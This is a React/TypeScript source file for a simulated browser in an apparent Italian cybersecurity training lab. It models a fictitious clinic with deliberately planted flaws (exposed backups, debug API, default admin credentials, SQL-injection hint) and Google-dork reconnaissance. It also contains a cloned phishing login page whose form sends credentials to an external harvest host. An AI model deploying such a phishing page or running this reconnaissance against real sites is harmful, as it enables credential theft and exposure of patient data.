import React, { useEffect, useState } from 'react';

export interface BrowserNetEvent {
  id: number;
  time: string;
  method: 'GET' | 'POST';
  host: string;
  path: string;
  status: number;
  type: string;
  size: string;
  durationMs: number;
  resHeaders: Record<string, string>;
}

export interface BrowserCookie {
  name: string;
  value: string;
  domain: string;
  httpOnly: boolean;
  secure: boolean;
  sameSite: string;
}

export interface BrowserCertInfo {
  secure: boolean;
  suspicious?: boolean;
  cn: string;
  issuer: string;
  validFrom: string;
  validTo: string;
  protocol: string;
  note: string;
}

export interface BrowserPageMeta {
  title: string;
  favicon: 'clinic' | 'search' | 'wp' | 'api' | 'mitre' | 'pdf' | 'warn' | 'phish';
  status: number;
  contentType: string;
  size: string;
  htmlSource: string;
  consoleLogs: { level: 'info' | 'warn' | 'error'; text: string }[];
  cookies: BrowserCookie[];
  cert: BrowserCertInfo;
}

export interface FakeBrowserProps {
  url: string;
  onNavigate: (nextUrl: string) => void;
  noteOn: boolean;
  onNetEvent?: (ev: Omit<BrowserNetEvent, 'id' | 'time'>) => void;
  onCookiesChange?: (cookies: BrowserCookie[]) => void;
}

type RouteKey =
  | 'newtab'
  | 'home'
  | 'reparti'
  | 'referti'
  | 'contatti'
  | 'admin'
  | 'wp_admin'
  | 'api_status'
  | 'phish'
  | 'robots'
  | 'backup'
  | 'doc_org'
  | 'doc_turni'
  | 'mitre'
  | 'notfound_404'
  | 'unreachable';

export function parseRoute(rawUrl: string): { key: RouteKey; host: string; path: string; query: string } {
  const trimmed = rawUrl.trim();
  if (!trimmed || trimmed.toLowerCase() === 'about:newtab' || trimmed.toLowerCase() === 'about:blank') {
    return { key: 'newtab', host: 'about:newtab', path: '/', query: '' };
  }
  const withProto = /^https?:\/\//i.test(trimmed) ? trimmed : `https://${trimmed}`;
  let host = '';
  let path = '/';
  let query = '';
  try {
    const parsed = new URL(withProto);
    host = parsed.hostname.toLowerCase();
    path = (parsed.pathname || '/').replace(/\/+$/, '') || '/';
    query = parsed.searchParams.get('q') ?? '';
  } catch {
    return { key: 'unreachable', host: trimmed, path: '/', query: '' };
  }

  const lp = path.toLowerCase();

  if (host === 'search.kali.local' || host === 'www.google.com' || host === 'google.com' || host === 'duckduckgo.com') {
    return { key: 'newtab', host, path, query };
  }
  if (host === 'attack.mitre.org' || host === 'mitre.org') {
    return { key: 'mitre', host, path, query };
  }
  if (host === 'login.santavenera-portal.org' || host === 'santavenera-portal.org') {
    return { key: 'phish', host, path, query };
  }
  if (host === 'www.santavenera.lab' || host === 'santavenera.lab') {
    if (lp === '/' || lp === '/index.html' || lp === '/index.php') return { key: 'home', host, path, query };
    if (lp === '/reparti') return { key: 'reparti', host, path, query };
    if (lp === '/referti') return { key: 'referti', host, path, query };
    if (lp === '/contatti' || lp === '/staff') return { key: 'contatti', host, path, query };
    if (lp === '/admin' || lp === '/login' || lp === '/login.php') return { key: 'admin', host, path, query };
    if (lp === '/wp-login.php' || lp === '/wp-admin') return { key: 'wp_admin', host, path, query };
    if (lp === '/api/v1/status' || lp === '/api/status' || lp === '/api') return { key: 'api_status', host, path, query };
    if (lp === '/robots.txt') return { key: 'robots', host, path, query };
    if (lp === '/backup' || lp === '/docs') return { key: 'backup', host, path, query };
    if (lp === '/docs/organigramma_2026.pdf' || lp === '/organigramma_2026.pdf') return { key: 'doc_org', host, path, query };
    if (lp === '/docs/turni_reparto_nov.pdf' || lp === '/turni_reparto_nov.pdf') return { key: 'doc_turni', host, path, query };
    return { key: 'notfound_404', host, path, query };
  }
  if (host === 'prenotazioni.santavenera.lab') {
    return lp === '/' ? { key: 'reparti', host, path, query } : { key: 'notfound_404', host, path, query };
  }
  if (host === 'referti.santavenera.lab') {
    return lp === '/' || lp === '/view' || lp === '/referti'
      ? { key: 'referti', host, path, query }
      : { key: 'notfound_404', host, path, query };
  }
  if (host === 'vpn.santavenera.lab' || host === 'portal.santavenera.lab') {
    return lp === '/' || lp === '/login' || lp === '/admin'
      ? { key: 'admin', host, path, query }
      : { key: 'notfound_404', host, path, query };
  }

  return { key: 'unreachable', host, path, query };
}

const DEFAULT_COOKIES: BrowserCookie[] = [
  { name: 'PHPSESSID', value: 'sv9f4a21c8e0b37d1a9c2e', domain: 'www.santavenera.lab', httpOnly: false, secure: false, sameSite: 'Lax' },
  { name: 'sv_consent', value: 'essential', domain: 'www.santavenera.lab', httpOnly: false, secure: false, sameSite: 'Lax' },
];

export function getPageMeta(rawUrl: string): BrowserPageMeta {
  const { key, host, path } = parseRoute(rawUrl);
  const isHttp = rawUrl.trim().toLowerCase().startsWith('http://');
  const clinicCert: BrowserCertInfo = isHttp
    ? {
        secure: false,
        cn: host,
        issuer: 'Nessun certificato TLS (HTTP in chiaro)',
        validFrom: '—',
        validTo: '—',
        protocol: 'HTTP/1.1 (non cifrato)',
        note: 'Il traffico in chiaro può essere intercettato sulla rete locale (MITM).',
      }
    : {
        secure: true,
        cn: '*.santavenera.lab',
        issuer: 'Clinica Santa Venera Internal CA',
        validFrom: '2026-01-10',
        validTo: '2027-01-10',
        protocol: 'TLS 1.3 · X25519 · AES_256_GCM',
        note: 'Certificato valido rilasciato alla clinica. Attenzione: i cookie di sessione non hanno il flag HttpOnly.',
      };

  if (key === 'newtab') {
    return {
      title: 'Nuova scheda — Ricerca OSINT',
      favicon: 'search',
      status: 200,
      contentType: 'text/html; charset=utf-8',
      size: '4.1 KB',
      htmlSource: `<!doctype html>
<html lang="it">
<head><title>Firefox ESR — Nuova scheda</title></head>
<body>
  <!-- Suggerimento OSINT: prova site:santavenera.lab filetype:pdf o inurl:backup -->
  <form action="https://search.kali.local/search" method="GET">
    <input name="q" placeholder="Cerca o inserisci una Google Dork..." />
  </form>
</body>
</html>`,
      consoleLogs: [
        { level: 'info', text: '[Firefox ESR 128.4] Profilo Kali Linux — modalità laboratorio isolato' },
        { level: 'info', text: '[OSINT] Motore di ricerca pronto per query e Google Dorks su santavenera.lab' },
      ],
      cookies: [],
      cert: {
        secure: true,
        cn: 'search.kali.local',
        issuer: 'Browser interno (pagina locale)',
        validFrom: '2026-01-01',
        validTo: '2028-01-01',
        protocol: 'Internal UI',
        note: 'Pagina iniziale del browser integrato di Kali Linux.',
      },
    };
  }

  if (key === 'phish') {
    return {
      title: 'Accesso Personale — Clinica Santa Venera',
      favicon: 'phish',
      status: 200,
      contentType: 'text/html; charset=utf-8',
      size: '6.8 KB',
      htmlSource: `<!doctype html>
<html lang="it">
<head><title>Clinica Santa Venera — Verifica Sessione</title></head>
<body>
  <!-- Clone generato con GoPhish / Evilginx2 -->
  <form id="sso-form" action="https://drop.red-ops.net/harvest.php" method="POST">
    <input type="hidden" name="campaign" value="sv_turni_dic2026" />
    <input name="email" placeholder="nome.cognome@santavenera.lab" />
    <input type="password" name="password" />
    <button type="submit">Accedi al Portale</button>
  </form>
  <script src="https://cdn.santavenera-portal.org/capture.min.js"></script>
</body>
</html>`,
      consoleLogs: [
        { level: 'warn', text: '[Security] Dominio login.santavenera-portal.org non coincide con santavenera.lab!' },
        { level: 'warn', text: '[Form] action punta a host esterno: https://drop.red-ops.net/harvest.php' },
      ],
      cookies: [
        { name: '_gophish_rid', value: 'trk_941c8a', domain: 'login.santavenera-portal.org', httpOnly: false, secure: true, sameSite: 'None' },
      ],
      cert: {
        secure: true,
        suspicious: true,
        cn: 'login.santavenera-portal.org',
        issuer: "Let's Encrypt R11 (DV automatico)",
        validFrom: '2026-12-04 (2 giorni fa!)',
        validTo: '2027-03-04',
        protocol: 'TLS 1.3 · Domain Validated (nessuna verifica identità)',
        note: 'ATTENZIONE: il lucchetto HTTPS indica solo traffico cifrato, NON che il sito sia autentico! Dominio sosia registrato 2 giorni fa.',
      },
    };
  }

  if (key === 'wp_admin') {
    return {
      title: 'Accedi ‹ Clinica Santa Venera — WordPress',
      favicon: 'wp',
      status: 200,
      contentType: 'text/html; charset=utf-8',
      size: '9.4 KB',
      htmlSource: `<!doctype html>
<html lang="it-IT">
<head>
  <meta name="generator" content="WordPress 6.4.1" />
  <link rel="stylesheet" href="/wp-content/plugins/clinic-booking-pro/assets/form.css?ver=1.4.2" />
  <!-- TODO: aggiornare clinic-booking-pro 1.4.2 -> 1.4.9 (fix CVE-2024-3819 RCE/LFI) -->
</head>
<body class="login">
  <form name="loginform" action="/wp-login.php" method="post">
    <input type="text" name="log" id="user_login" />
    <input type="password" name="pwd" id="user_pass" />
  </form>
</body>
</html>`,
      consoleLogs: [
        { level: 'info', text: '[WP] Meta generator esposto: WordPress 6.4.1' },
        { level: 'warn', text: '[WPScan Hint] Plugin rilevato: clinic-booking-pro v1.4.2 (noto vulnerabile)' },
      ],
      cookies: [
        ...DEFAULT_COOKIES,
        { name: 'wordpress_test_cookie', value: 'WP+Cookie+check', domain: 'www.santavenera.lab', httpOnly: false, secure: false, sameSite: 'Lax' },
      ],
      cert: clinicCert,
    };
  }

  if (key === 'api_status') {
    return {
      title: 'api/v1/status — JSON',
      favicon: 'api',
      status: 200,
      contentType: 'application/json; charset=utf-8',
      size: '1.1 KB',
      htmlSource: `{
  "status": "ok",
  "clinic": "Clinica Santa Venera",
  "server": "Apache/2.4.69 (Debian)",
  "php": "8.2.18",
  "debug_mode": true,
  "cms": { "name": "WordPress", "version": "6.4.1", "plugin": "clinic-booking-pro@1.4.2" },
  "internal_services": {
    "db_host": "172.18.0.3",
    "vpn_portal": "vpn.santavenera.lab",
    "backup_path": "/backup/"
  }
}`,
      consoleLogs: [
        { level: 'warn', text: '[API] Endpoint /api/v1/status accessibile senza autenticazione con debug_mode=true!' },
      ],
      cookies: DEFAULT_COOKIES,
      cert: clinicCert,
    };
  }

  if (key === 'referti') {
    return {
      title: 'Area Referti Online — Clinica Santa Venera',
      favicon: 'clinic',
      status: 200,
      contentType: 'text/html; charset=utf-8',
      size: '12.2 KB',
      htmlSource: `<!doctype html>
<html lang="it">
<head><title>Area Referti — Clinica Santa Venera</title></head>
<body>
  <!-- FIXME: parametrizzare query in /api/v1/referti.php (ora usa concatenazione diretta $_POST['id']) -->
  <form id="referti-form" action="/referti" method="POST">
    <input name="id" placeholder="Codice referto (es. 101)" />
    <button type="submit">Visualizza Referto</button>
  </form>
</body>
</html>`,
      consoleLogs: [
        { level: 'info', text: '[Portal] Modulo Referti caricato (endpoint /api/v1/referti.php)' },
        { level: 'warn', text: '[Security] Nessun header Content-Security-Policy o X-Frame-Options rilevato' },
      ],
      cookies: DEFAULT_COOKIES,
      cert: clinicCert,
    };
  }

  if (key === 'admin') {
    return {
      title: 'SSO Area Dipendenti — Clinica Santa Venera',
      favicon: 'clinic',
      status: 200,
      contentType: 'text/html; charset=utf-8',
      size: '10.6 KB',
      htmlSource: `<!doctype html>
<html lang="it">
<head><title>Area Dipendenti — SSO Santa Venera</title></head>
<body>
  <!-- NOTE IT: disabilitare credenziali di collaudo admin/admin prima della messa in produzione! -->
  <!-- MFA non ancora abilitata su /admin e vpn.santavenera.lab -->
  <form action="/admin/auth" method="POST">
    <input name="username" autocomplete="username" />
    <input type="password" name="password" />
  </form>
</body>
</html>`,
      consoleLogs: [
        { level: 'info', text: '[SSO] Gateway autenticazione staff caricato (MFA: disattivata)' },
        { level: 'warn', text: '[Cookie] PHPSESSID impostato senza flag HttpOnly / Secure (vulnerabile a furto sessione)' },
      ],
      cookies: DEFAULT_COOKIES,
      cert: clinicCert,
    };
  }

  if (key === 'backup' || key === 'robots') {
    return {
      title: key === 'robots' ? 'robots.txt — santavenera.lab' : 'Index of /backup/ — santavenera.lab',
      favicon: 'warn',
      status: 200,
      contentType: key === 'robots' ? 'text/plain' : 'text/html',
      size: key === 'robots' ? '0.4 KB' : '2.8 KB',
      htmlSource:
        key === 'robots'
          ? `User-agent: *\nDisallow: /admin/\nDisallow: /backup/\nDisallow: /wp-admin/\nDisallow: /api/v1/status\nDisallow: /referti/`
          : `<!-- Apache mod_autoindex attivo: Options +Indexes -->\n<h1>Index of /backup/</h1>\n<ul>\n  <li><a href="ehr_dump_2026.sql.gz">ehr_dump_2026.sql.gz</a> (4.2M)</li>\n  <li><a href="config.php.bak">config.php.bak</a> (2.1K)</li>\n  <li><a href="turni_reparto_2026.pdf">turni_reparto_2026.pdf</a> (310K)</li>\n</ul>`,
      consoleLogs: [
        {
          level: 'warn',
          text: key === 'robots' ? '[OSINT] robots.txt espone percorsi sensibili (/admin, /backup, /api/v1/status)' : '[Apache] Directory listing abilitato su /backup/ — file di backup scaricabili!',
        },
      ],
      cookies: DEFAULT_COOKIES,
      cert: clinicCert,
    };
  }

  if (key === 'doc_org' || key === 'doc_turni') {
    return {
      title: key === 'doc_org' ? 'organigramma_2026.pdf' : 'turni_reparto_nov.pdf',
      favicon: 'pdf',
      status: 200,
      contentType: 'application/pdf',
      size: key === 'doc_org' ? '418 KB' : '310 KB',
      htmlSource: `%PDF-1.7\n% Author: segreteria@santavenera.lab\n% Creator: LibreOffice 7.6 (Windows 10)\n% Metadata: Interno — Clinica Santa Venera (pubblicato in /docs/)`,
      consoleLogs: [{ level: 'info', text: '[PDF.js] Metadati documento: Author=segreteria@santavenera.lab · OS=Windows 10' }],
      cookies: DEFAULT_COOKIES,
      cert: clinicCert,
    };
  }

  if (key === 'mitre') {
    return {
      title: 'MITRE ATT&CK® Enterprise Matrix',
      favicon: 'mitre',
      status: 200,
      contentType: 'text/html; charset=utf-8',
      size: '18.4 KB',
      htmlSource: `<!doctype html><html><head><title>MITRE ATT&CK Enterprise</title></head><body><!-- Mappa tattiche TA0043..TA0040 --></body></html>`,
      consoleLogs: [{ level: 'info', text: '[MITRE] Caricata matrice di riferimento Enterprise (14 tattiche)' }],
      cookies: [],
      cert: {
        secure: true,
        cn: 'attack.mitre.org',
        issuer: 'DigiCert Global G2 TLS RSA SHA256',
        validFrom: '2026-02-01',
        validTo: '2027-02-01',
        protocol: 'TLS 1.3 · Mirror offline BREACH',
        note: 'Riferimento didattico locale al framework MITRE ATT&CK Enterprise.',
      },
    };
  }

  if (key === 'notfound_404' || key === 'unreachable') {
    return {
      title: key === 'notfound_404' ? `404 Not Found — ${host}` : `Impossibile raggiungere ${host}`,
      favicon: 'warn',
      status: key === 'notfound_404' ? 404 : 0,
      contentType: 'text/html',
      size: '0.6 KB',
      htmlSource:
        key === 'notfound_404'
          ? `<html><head><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL ${path} was not found.</p><address>Apache/2.4.69 (Debian) Server at ${host} Port 443</address></body></html>`
          : `<!-- DNS_PROBE_FINISHED_NXDOMAIN: la rete Docker del laboratorio (internal: true) blocca Internet -->`,
      consoleLogs: [
        {
          level: 'error',
          text: key === 'notfound_404' ? `GET ${path} 404 (Not Found) — Apache/2.4.69 (Debian)` : `net::ERR_NAME_NOT_RESOLVED per ${host} (rete lab isolata)`,
        },
      ],
      cookies: [],
      cert: clinicCert,
    };
  }

  // Default: home, reparti, contatti
  return {
    title:
      key === 'reparti'
        ? 'Reparti & Prenotazioni — Clinica Santa Venera'
        : key === 'contatti'
          ? 'Staff & Contatti — Clinica Santa Venera'
          : 'Clinica Santa Venera — Poliambulatorio & Portale Pazienti',
    favicon: 'clinic',
    status: 200,
    contentType: 'text/html; charset=utf-8',
    size: '18.9 KB',
    htmlSource: `<!doctype html>
<html lang="it">
<head>
  <meta charset="utf-8" />
  <title>Clinica Santa Venera — Portale Pazienti</title>
  <meta name="generator" content="WordPress 6.4.1 / clinic-booking-pro 1.4.2" />
  <!-- TODO (m.rinaldi): rimuovere directory /backup/ e disattivare /api/v1/status prima dell'audit -->
</head>
<body>
  <header>Clinica Santa Venera · CUP 080-555-0199</header>
  <nav>
    <a href="/reparti">Reparti</a>
    <a href="/referti">Area Referti</a>
    <a href="/contatti">Staff</a>
    <a href="/admin">Area Dipendenti</a>
    <!-- <a href="/wp-login.php">CMS Admin</a> -->
  </nav>
</body>
</html>`,
    consoleLogs: [
      { level: 'info', text: '[Clinica Santa Venera] Portale v2.4 inizializzato · API: /api/v1/status' },
      { level: 'warn', text: '[DevTools] Trovati commenti HTML e header Server: Apache/2.4.69 esposti' },
    ],
    cookies: DEFAULT_COOKIES,
    cert: clinicCert,
  };
}

const REFERTI_DB = [
  { id: '101', codice: 'SV-2026-0101', paziente: 'Rossi Mario', reparto: 'Laboratorio Analisi', esame: 'Emocromo completo + PCR', stato: 'Refertato', data: '2026-11-28', note: 'Valori nella norma' },
  { id: '102', codice: 'SV-2026-0102', paziente: 'Bianchi Giulia', reparto: 'Radiologia', esame: 'RMN Encefalo con mdc', stato: 'Refertato', data: '2026-11-30', note: 'Controllo tra 6 mesi' },
  { id: '103', codice: 'SV-2026-0103', paziente: 'Verdi Luca', reparto: 'Cardiologia', esame: 'ECG da sforzo + Eco', stato: 'In verifica', data: '2026-12-02', note: 'Allergia: penicillina' },
  { id: '104', codice: 'SV-2026-0104', paziente: 'De Santis Anna', reparto: 'Pronto Soccorso', esame: 'RX Torace urgente', stato: 'Refertato', data: '2026-12-04', note: 'Dimessa con terapia' },
];

const DORK_INDEX: { url: string; title: string; snippet: string; tags: string[] }[] = [
  {
    url: 'https://www.santavenera.lab/',
    title: 'Clinica Santa Venera — Poliambulatorio & Portale Pazienti',
    snippet: 'Prenotazione visite specialistiche, ritiro referti online e contatti dei reparti della Clinica Santa Venera.',
    tags: ['santavenera', 'clinica', 'home', 'site:santavenera.lab'],
  },
  {
    url: 'https://www.santavenera.lab/docs/organigramma_2026.pdf',
    title: '[PDF] Organigramma 2026 — Clinica Santa Venera (Uso Interno)',
    snippet: 'Direttore Sanitario Dott. Antonio Ferri (primario@santavenera.lab), Resp. IT Ing. Marco Rinaldi, Helpdesk int. 402, VPN staff...',
    tags: ['pdf', 'filetype:pdf', 'organigramma', 'email', 'staff', 'santavenera', 'site:santavenera.lab'],
  },
  {
    url: 'https://www.santavenera.lab/docs/turni_reparto_nov.pdf',
    title: '[PDF] Turni di Reparto Novembre 2026 — Corsia B & Accettazione',
    snippet: 'Turno notte 22:00-06:00 porta est, postazione condivisa sportello 3 (operatore), archivio /backup/...',
    tags: ['pdf', 'filetype:pdf', 'turni', 'reparto', 'santavenera', 'site:santavenera.lab'],
  },
  {
    url: 'https://www.santavenera.lab/backup',
    title: 'Index of /backup/ — Apache Directory Listing',
    snippet: 'ehr_dump_2026.sql.gz (4.2M) · config.php.bak (2.1K) · turni_reparto_2026.pdf (310K) — Apache/2.4.69 (Debian)',
    tags: ['backup', 'inurl:backup', 'index of', 'intitle:index', 'sql', 'config', 'santavenera', 'site:santavenera.lab'],
  },
  {
    url: 'https://www.santavenera.lab/admin',
    title: 'SSO Area Dipendenti — Clinica Santa Venera',
    snippet: 'Portale riservato al personale sanitario e amministrativo. Accesso remoto VPN e gestione cartelle EHR.',
    tags: ['admin', 'login', 'inurl:admin', 'inurl:login', 'vpn', 'santavenera', 'site:santavenera.lab'],
  },
  {
    url: 'https://www.santavenera.lab/wp-login.php',
    title: 'Accedi ‹ Clinica Santa Venera — WordPress',
    snippet: 'Pannello CMS WordPress 6.4.1 con plugin clinic-booking-pro 1.4.2.',
    tags: ['wp', 'wordpress', 'wp-login', 'inurl:wp', 'inurl:admin', 'plugin', 'santavenera', 'site:santavenera.lab'],
  },
  {
    url: 'https://www.santavenera.lab/referti',
    title: 'Area Referti Online — Ritiro Esami Clinica Santa Venera',
    snippet: 'Inserisci il codice referto numerico per visualizzare gli esiti di laboratorio e radiologia.',
    tags: ['referti', 'inurl:referti', 'sqli', 'esami', 'santavenera', 'site:santavenera.lab'],
  },
  {
    url: 'https://www.santavenera.lab/api/v1/status',
    title: 'JSON API Status — /api/v1/status (Debug attivo)',
    snippet: '{"server":"Apache/2.4.69","php":"8.2.18","debug_mode":true,"db_host":"172.18.0.3","backup_path":"/backup/"}',
    tags: ['api', 'json', 'status', 'inurl:api', 'debug', 'santavenera', 'site:santavenera.lab'],
  },
  {
    url: 'https://www.santavenera.lab/robots.txt',
    title: 'robots.txt — www.santavenera.lab',
    snippet: 'User-agent: * Disallow: /admin/ Disallow: /backup/ Disallow: /wp-admin/ Disallow: /api/v1/status',
    tags: ['robots', 'robots.txt', 'disallow', 'santavenera', 'site:santavenera.lab'],
  },
];

const SITE_NAV: { label: string; url: string; key: RouteKey }[] = [
  { label: 'Home', url: 'https://www.santavenera.lab/', key: 'home' },
  { label: 'Reparti', url: 'https://www.santavenera.lab/reparti', key: 'reparti' },
  { label: 'Area Referti', url: 'https://www.santavenera.lab/referti', key: 'referti' },
  { label: 'Staff & Contatti', url: 'https://www.santavenera.lab/contatti', key: 'contatti' },
  { label: 'Area Dipendenti', url: 'https://www.santavenera.lab/admin', key: 'admin' },
];

const STD_HEADERS: Record<string, string> = {
  Server: 'Apache/2.4.69 (Debian)',
  'X-Powered-By': 'PHP/8.2.18',
  'Content-Type': 'text/html; charset=UTF-8',
  'Set-Cookie': 'PHPSESSID=sv9f4a21c8e0b37d1a9c2e; path=/',
};

export const FakeClinicBrowser: React.FC<FakeBrowserProps> = ({ url, onNavigate, noteOn, onNetEvent, onCookiesChange }) => {
  const { key: route, host, path, query: initialQuery } = parseRoute(url);

  // Stato ricerca / Google Dorks (Nuova scheda)
  const [dorkInput, setDorkInput] = useState(initialQuery || '');
  const [dorkSubmitted, setDorkSubmitted] = useState(initialQuery || '');

  useEffect(() => {
    if (route === 'newtab') {
      setDorkInput(initialQuery || '');
      setDorkSubmitted(initialQuery || '');
    }
  }, [route, initialQuery]);

  // Stato interattivo Area Referti + selettore 3 livelli di hardening SQL
  const [refertoQuery, setRefertoQuery] = useState('101');
  const [refertoSubmitted, setRefertoSubmitted] = useState<string | null>(null);
  const [sqlLevel, setSqlLevel] = useState<'base' | 'error' | 'hardened'>('base');

  // Stato interattivo Login Dipendenti & WordPress
  const [loginUser, setLoginUser] = useState('');
  const [loginPass, setLoginPass] = useState('');
  const [loginState, setLoginState] = useState<'idle' | 'ok' | 'err'>('idle');
  const [adminTab, setAdminTab] = useState<'pazienti' | 'sessioni' | 'sistema'>('pazienti');

  // Stato Phishing (zero spoiler prima dell'invio!)
  const [phishUser, setPhishUser] = useState('');
  const [phishPass, setPhishPass] = useState('');
  const [phishCaptured, setPhishCaptured] = useState(false);

  // Stato interattivo Backup preview
  const [backupFile, setBackupFile] = useState<string | null>(null);

  // Stato interattivo Prenotazione rapida + Cookie banner
  const [bookingSpec, setBookingSpec] = useState('Cardiologia');
  const [bookingSent, setBookingSent] = useState(false);
  const [cookieDismissed, setCookieDismissed] = useState(false);

  // ---------------- NUOVA SCHEDA / GOOGLE DORKS ----------------
  if (route === 'newtab') {
    const q = dorkSubmitted.trim().toLowerCase();
    const results = q
      ? DORK_INDEX.filter((item) => {
          const tokens = q.split(/\s+/).filter(Boolean);
          const hay = `${item.url} ${item.title} ${item.snippet} ${item.tags.join(' ')}`.toLowerCase();
          return tokens.every((t) => hay.includes(t.replace(/^["']|["']$/g, '')));
        })
      : [];

    const runDork = (term: string) => {
      setDorkInput(term);
      setDorkSubmitted(term);
      onNetEvent?.({
        method: 'GET',
        host: 'search.kali.local',
        path: `/search?q=${encodeURIComponent(term)}`,
        status: 200,
        type: 'document',
        size: '4.6 KB',
        durationMs: 38,
        resHeaders: { 'Content-Type': 'text/html; charset=UTF-8', 'X-Search-Mode': 'OSINT-Dorks' },
      });
    };

    return (
      <div style={{ background: '#f8fafc', minHeight: '100%', padding: '16px 14px', fontFamily: 'system-ui, -apple-system, sans-serif', color: '#1f2328' }}>
        <div style={{ maxWidth: 520, margin: '0 auto' }}>
          <div style={{ textAlign: 'center', marginBottom: 14 }}>
            <div style={{ fontSize: '1.15rem', fontWeight: 800, letterSpacing: '-0.02em', color: '#0f3d5e' }}>
              <span style={{ color: '#2563eb' }}>K</span>
              <span style={{ color: '#dc2626' }}>a</span>
              <span style={{ color: '#d97706' }}>l</span>
              <span style={{ color: '#2563eb' }}>i</span>
              <span style={{ color: '#16a34a' }}>Search</span>{' '}
              <span style={{ fontSize: '0.68rem', fontWeight: 600, color: '#64748b', verticalAlign: 'middle' }}>OSINT · Dorks</span>
            </div>
          </div>

          <form
            onSubmit={(ev) => {
              ev.preventDefault();
              runDork(dorkInput);
            }}
            style={{ display: 'flex', gap: 6, marginBottom: 10 }}
          >
            <input
              value={dorkInput}
              onChange={(ev) => setDorkInput(ev.target.value)}
              placeholder="Cerca o digita una dork (es. site:santavenera.lab filetype:pdf)"
              style={{
                flex: 1,
                padding: '7px 11px',
                borderRadius: 18,
                border: '1px solid #cbd5e1',
                background: '#fff',
                fontSize: '0.75rem',
                fontFamily: 'var(--font-mono)',
                boxShadow: '0 1px 3px rgba(15,23,42,0.06)',
              }}
            />
            <button type="submit" style={{ ...primaryBtnStyle, borderRadius: 18, padding: '6px 14px' }}>
              Cerca
            </button>
          </form>

          <div style={{ display: 'flex', flexWrap: 'wrap', gap: 5, justifyContent: 'center', marginBottom: 14 }}>
            {[
              'site:santavenera.lab filetype:pdf',
              'inurl:backup',
              'inurl:wp-login',
              'inurl:api',
              'site:santavenera.lab',
            ].map((chip) => (
              <button
                key={chip}
                type="button"
                onClick={() => runDork(chip)}
                style={{
                  background: '#eef2ff',
                  color: '#1e40af',
                  border: '1px solid #c7d2fe',
                  borderRadius: 12,
                  padding: '2px 8px',
                  fontSize: '0.64rem',
                  fontFamily: 'var(--font-mono)',
                  cursor: 'pointer',
                }}
              >
                {chip}
              </button>
            ))}
          </div>

          {q ? (
            <div style={{ display: 'flex', flexDirection: 'column', gap: 8 }}>
              <div style={{ fontSize: '0.68rem', color: '#64748b' }}>
                Circa {results.length} risultati per <code>{dorkSubmitted}</code> (0,04 secondi)
              </div>
              {results.length === 0 ? (
                <div style={cardStyle}>
                  Nessun risultato indicizzato nel laboratorio per <code>{dorkSubmitted}</code>. Prova una delle dork suggerite sopra.
                </div>
              ) : (
                results.map((r) => (
                  <div
                    key={r.url}
                    onClick={() => onNavigate(r.url)}
                    style={{ ...cardStyle, cursor: 'pointer', transition: 'border-color 0.15s' }}
                  >
                    <div style={{ fontSize: '0.64rem', color: '#15803d', fontFamily: 'var(--font-mono)' }}>{r.url}</div>
                    <div style={{ fontSize: '0.8rem', fontWeight: 700, color: '#1d4ed8', textDecoration: 'underline', margin: '2px 0' }}>
                      {r.title}
                    </div>
                    <div style={{ fontSize: '0.7rem', color: '#475569', lineHeight: 1.4 }}>{r.snippet}</div>
                  </div>
                ))
              )}
            </div>
          ) : (
            <div>
              <div style={{ fontSize: '0.66rem', fontWeight: 700, color: '#64748b', textTransform: 'uppercase', letterSpacing: '0.05em', marginBottom: 7 }}>
                Accesso rapido · Laboratorio BREACH
              </div>
              <div style={{ display: 'grid', gridTemplateColumns: 'repeat(auto-fill, minmax(125px, 1fr))', gap: 8 }}>
                {[
                  { label: 'Clinica Home', sub: 'santavenera.lab', url: 'https://www.santavenera.lab/', accent: '#0f3d5e' },
                  { label: 'Area Referti', sub: '/referti (SQLi)', url: 'https://www.santavenera.lab/referti', accent: '#0284c7' },
                  { label: 'WordPress CMS', sub: '/wp-login.php', url: 'https://www.santavenera.lab/wp-login.php', accent: '#1e3a8a' },
                  { label: 'SSO Dipendenti', sub: '/admin', url: 'https://www.santavenera.lab/admin', accent: '#0f766e' },
                  { label: 'API Status', sub: '/api/v1/status', url: 'https://www.santavenera.lab/api/v1/status', accent: '#7c3aed' },
                  { label: 'Backup esposti', sub: '/backup/', url: 'https://www.santavenera.lab/backup', accent: '#b45309' },
                  { label: 'Clone Phishing', sub: 'santavenera-portal.org', url: 'https://login.santavenera-portal.org/', accent: '#b91c1c' },
                  { label: 'MITRE ATT&CK', sub: 'attack.mitre.org', url: 'https://attack.mitre.org/', accent: '#991b1b' },
                ].map((tile) => (
                  <button
                    key={tile.url}
                    type="button"
                    onClick={() => onNavigate(tile.url)}
                    style={{
                      ...cardStyle,
                      textAlign: 'left',
                      cursor: 'pointer',
                      borderTop: `3px solid ${tile.accent}`,
                      padding: '8px 9px',
                    }}
                  >
                    <div style={{ fontSize: '0.73rem', fontWeight: 700, color: '#0f172a' }}>{tile.label}</div>
                    <div style={{ fontSize: '0.62rem', color: '#64748b', fontFamily: 'var(--font-mono)', marginTop: 2 }}>{tile.sub}</div>
                  </button>
                ))}
              </div>
            </div>
          )}
        </div>
      </div>
    );
  }

  // ---------------- PHISHING CLONE (ZERO SPOILER!) ----------------
  if (route === 'phish') {
    return (
      <div style={{ fontFamily: 'system-ui, -apple-system, sans-serif', color: '#1f2328', background: '#f1f5f9', minHeight: '100%', display: 'flex', flexDirection: 'column' }}>
        <header style={{ background: 'linear-gradient(135deg, #0b3554 0%, #14537a 100%)', color: '#fff', padding: '12px 16px', display: 'flex', justifyContent: 'space-between', alignItems: 'center' }}>
          <div>
            <div style={{ fontWeight: 800, fontSize: '0.9rem', letterSpacing: '0.01em' }}>✚ CLINICA SANTA VENERA</div>
            <div style={{ fontSize: '0.64rem', opacity: 0.85 }}>Single Sign-On · Portale Personale Sanitario</div>
          </div>
          <span style={{ fontSize: '0.62rem', background: 'rgba(255,255,255,0.16)', padding: '3px 8px', borderRadius: 12 }}>
            SSO v3.2
          </span>
        </header>

        <main style={{ flex: 1, padding: 16, display: 'flex', flexDirection: 'column', alignItems: 'center', justifyContent: 'center' }}>
          <div style={{ ...cardStyle, width: '100%', maxWidth: 340, padding: 16, boxShadow: '0 6px 20px rgba(15,23,42,0.08)' }}>
            {phishCaptured ? (
              <div style={{ background: '#fef2f2', border: '1px solid #f87171', borderRadius: 6, padding: 11, color: '#991b1b', fontSize: '0.72rem', lineHeight: 1.45 }}>
                <div style={{ fontWeight: 800, fontSize: '0.78rem', marginBottom: 5 }}>
                  ⚠ CREDENZIALI CATTURATE DAL SITO CLONE (MITRE T1566.002)
                </div>
                <div style={{ marginBottom: 6 }}>
